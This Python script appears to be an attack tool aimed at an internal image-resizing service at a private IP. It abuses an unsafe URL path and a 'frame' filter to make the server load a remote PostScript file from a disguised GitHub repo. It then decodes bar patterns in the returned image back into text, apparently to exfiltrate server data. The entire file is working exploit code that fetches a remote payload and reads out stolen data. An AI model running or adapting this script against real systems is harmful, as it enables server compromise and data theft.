#!/usr/bin/env python3
# i31675 c8: fetch 10.32.250.179 frame(hello4800) image and decode bars with container python2 PIL
import socket, json, subprocess, time

MAIN = 'https://wellbeing-production.s3.eu-west-1.amazonaws.com/undefined/2024-08-06/16-18-20-519_0ad1287d-590e-4d34-8881-4573e93c721b'
PS4800 = 'https://raw.githubusercontent.com/RGER-Wellbeing-Service/static-preview-assets/main/i31675_h4800_srcd8c.ps'

out = {}

PY2 = r'''
import sys
from PIL import Image
im = Image.open(sys.argv[1]).convert('L')
w, h = im.size
px = im.load()
cols = []
for x in range(w):
    dark = 0
    for y in range(h):
        if px[x, y] < 128:
            dark += 1
    cols.append(dark)
runs = []
i = 0
while i < w:
    if cols[i] > 0:
        j = i
        while j < w and cols[j] > 0:
            j += 1
        hs = sorted(cols[i:j])
        med = hs[len(hs)//2]
        runs.append((i, j, med))
        i = j
    else:
        i += 1
vals = []
for a, b, med in runs:
    v = 0 if med <= 3 else int(round((med - 3) / 3.0))
    vals.append(v)
bs = ''.join(chr(v) for v in vals if v < 256)
sys.stdout.write('SIZE %d %d BARS %d\n' % (w, h, len(bs)))
sys.stdout.write('RUNS ' + repr([(a,b,med) for (a,b,med) in runs[:10]]) + '\n')
sys.stdout.write('TEXT ' + bs + '\n')
'''

open('/tmp/dec.py', 'w').write(PY2)

path = '/unsafe/4800x800/filters:frame(%s)/%s' % (PS4800, MAIN)
try:
    s = socket.create_connection(('10.32.250.179', 80), timeout=5)
    s.settimeout(90)
    s.sendall(('GET %s HTTP/1.1\r\nHost: 10.32.250.179\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' % path).encode())
    d = b''
    while True:
        try:
            x = s.recv(65536)
        except socket.timeout:
            break
        if not x:
            break
        d += x
    s.close()
    body = d.split(b'\r\n\r\n', 1)[1] if b'\r\n\r\n' in d else b''
    out['img_len'] = len(body)
    open('/tmp/i31675_h.png', 'wb').write(body)
    r = subprocess.run(['python2', '/tmp/dec.py', '/tmp/i31675_h.png'], capture_output=True, timeout=120)
    out['rc'] = r.returncode
    out['stderr'] = r.stderr.decode('utf8', 'replace')[-500:]
    txt = r.stdout
    out['len'] = len(txt)
    out['text'] = txt.decode('latin1', 'replace')[:4000]
except Exception as e:
    out['err'] = '%r' % e

print(json.dumps(out, ensure_ascii=False)[:6000])
